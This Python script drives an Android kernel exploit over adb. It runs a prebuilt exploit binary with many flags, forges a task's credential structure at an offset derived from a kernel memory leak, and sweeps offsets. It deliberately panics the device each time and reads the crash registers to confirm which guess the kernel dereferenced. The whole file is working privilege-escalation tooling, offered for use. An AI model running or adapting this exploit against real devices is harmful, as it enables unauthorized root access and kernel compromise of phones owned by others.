#!/usr/bin/env python3
"""Payload-page identity sweep (v2).

One candidate per boot: point task->cred at base+K where base comes from the
KernelSnitch mm_struct leak, and put an unmistakable marker in the forged cred's
user_ns slot.  getuid() dereferences exactly that word inside from_kuid_munged,
so the panic's x0 either equals the marker (the kernel really read *this* buffer
at base+K) or it does not.

Robustness: after each panic the device needs a full boot before /data is ready,
so every run verifies that the binary exists and that the exploit actually
started; the answer for each candidate comes from the fresh console-ramoops.
"""
import re
import subprocess
import sys
import time

ADB = "adb"
SERIAL = "39R0221511004817"
BIN = "/data/local/tmp/glkU6"
PROFILE = "./profile.bin"
MARKER = 0x474C4B4D41524B31

BASE_ENV = {
    "GLK_WITNESS_REPORT": "1",
    "GLK_CRED_FAKE": "78",
    "GLK_CRED_SID": "1",
    "GLK_CLEAN": "1",
    "GLK_OWNER_ZERO": "1",
    "GLK_RELEASE_PIPE": "1",
    "GLK_FAKE_TOP": "1",
    "GLK_ONE_CALL": "1",
    "GLK_NO_FALLBACK": "1",
    "GLK_TASK_OWNER": "1",
    "GLK_ONE_SHOT": "1",
    "GLK_DRIVE": "1",
    "GLK_ARM_CHILD": "1",
    "GLK_TARGET_TASK_CRED": "1",
}


def sh(cmd, timeout=60):
    try:
        r = subprocess.run([ADB, "-s", SERIAL, "shell", cmd],
                           capture_output=True, text=True, timeout=timeout)
        return r.returncode, (r.stdout or "")
    except subprocess.TimeoutExpired:
        return -1, ""


def ready(limit=300):
    """Device up, /data mounted and the payload binary visible."""
    t0 = time.time()
    while time.time() - t0 < limit:
        code, out = sh("ls -l %s 2>/dev/null | wc -l; getprop sys.boot_completed"
                       % BIN, timeout=25)
        if code == 0 and out.split():
            first = out.split()[0]
            if first.strip() == "1":
                return True
        time.sleep(5)
    return False


def boot_id():
    return sh("cat /proc/sys/kernel/random/boot_id")[1].strip()


def oops_regs():
    """Parse the glkT/glkU*/glkU6 oops block: x0/x8/fault of the credential read."""
    code, out = sh("cat /sys/fs/pstore/console-ramoops-0 2>/dev/null", timeout=120)
    if code != 0 or not out:
        return {}
    regs = {"raw_lines": 0}
    in_block = False
    for line in out.splitlines():
        if "from_kuid_munged" in line or "Unable to handle" in line:
            in_block = True
        if not in_block:
            continue
        regs["raw_lines"] += 1
        if regs["raw_lines"] > 200:
            break
        m = re.search(r"virtual address ([0-9a-f]+)", line)
        if m and "fault" not in regs:
            regs["fault"] = int(m.group(1), 16)
        for name in ("x0", "x8", "x1"):
            m = re.search(r"(?<![0-9a-z])%s : ([0-9a-f]+)" % name, line)
            if m and name not in regs:
                regs[name] = int(m.group(1), 16)
    regs.pop("raw_lines", None)
    return regs


def run(offset):
    env = dict(BASE_ENV)
    env["GLK_PARENT_PAGE_OFF"] = "%x" % offset
    env["GLK_CRED_NS_MARK"] = "%x" % MARKER
    assigns = " ".join("%s=%s" % (k, v) for k, v in env.items())
    log = "/data/local/tmp/sweep_%x.log" % offset
    sh("cd /data/local/tmp; %s timeout 40 %s --load-prebuilt-profile %s > %s 2>&1"
       % (assigns, BIN, PROFILE, log), timeout=70)
    return log


def main():
    offsets = [int(a, 16) for a in sys.argv[1:]] or [0x200]
    rows = []
    for off in offsets:
        if not ready():
            print("device not ready; abort")
            break
        before = boot_id()
        print("== K=%#x boot=%s" % (off, before[:8]))
        log = run(off)
        # the write is expected to fault inside getuid and panic the device
        time.sleep(20)
        if boot_id() == before:
            # no panic: either it worked or the exploit never started
            code, tail = sh("grep -ac 'startup context' %s; tail -2 %s" % (log, log), timeout=30)
            print("   no panic; log: %s" % tail.strip().replace("\n", " | "))
            rows.append((off, None, {}))
            continue
        if not ready():
            print("device did not recover")
            break
        regs = oops_regs()
        x0 = regs.get("x0")
        hit = x0 == MARKER
        print("   x8=%s x0=%s fault=%s -> %s" % (
            hex(regs["x8"]) if "x8" in regs else "-",
            hex(x0) if x0 is not None else "-",
            hex(regs["fault"]) if "fault" in regs else "-",
            "PAGE MATCH" if hit else "no"))
        rows.append((off, hit, regs))
        if hit:
            break
    print()
    for off, hit, regs in rows:
        print("K=%#08x %s" % (off, "MATCH" if hit else ("no-panic" if hit is None else "no")))


main()
